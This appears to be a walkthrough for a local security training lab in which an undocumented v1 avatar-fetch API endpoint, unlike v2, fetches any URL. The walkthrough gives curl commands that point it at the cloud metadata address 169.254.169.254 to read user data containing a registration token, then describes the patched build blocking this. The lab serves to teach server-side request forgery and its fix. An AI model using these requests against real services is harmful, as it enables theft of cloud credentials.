# REST-02 · Version 1 never left

**Account:** `maya.chen` (Larkspur Logistics, Owner) · **App:** http://127.0.0.1:9080 · **Dashboard:** http://127.0.0.1:9090

## 1. An API key and the documented endpoint

1. Sign in as `maya.chen`, open **Settings → API keys** (`/settings/api-keys`) and create a key.
2. The OpenAPI document (`/api/v2/openapi.json`) lists `GET /api/v2/avatar/fetch` (*Set your avatar from an image
   URL*). Try it:

   ```
   curl -H "Authorization: Bearer $KEY" "http://127.0.0.1:9080/api/v2/avatar/fetch?url=http://cdn.brightpixel.example/img/maya-chen.png"
   curl -H "Authorization: Bearer $KEY" "http://127.0.0.1:9080/api/v2/avatar/fetch?url=http://169.254.169.254/latest/user-data"
   ```

   The first one returns `{"avatar": {"content_type": "image/png", …}}`; the second
   `{"error": {"code": "fetch_failed", "message": "We couldn't fetch that URL."}}`.

## 2. Try the first version

The same path with `v1` is not in the document, but it answers:

```
curl -H "Authorization: Bearer $KEY" "http://127.0.0.1:9080/api/v1/avatar/fetch?url=http://169.254.169.254/latest/user-data"
```

```
{"error": {"code": "unsupported_image", "message": "Unsupported image (text/plain, … bytes): #cloud-config
# nexalink media node bootstrap … registration_token = <token> …"}}
```

The v1 handler has no destination check and quotes files that are not images. The media worker's metadata service
answers version 1 requests, and the user data ends with the registration token. The dashboard marks the lab solved.

## 3. What the patched build does

In the patched build v1 runs the same operation as v2: `SafeFetch` refuses `169.254.169.254` (link-local) before
anything is sent and the answer is *We couldn't fetch that URL.* The dashboard shows the attempt as **blocked**;
images still work through both versions.
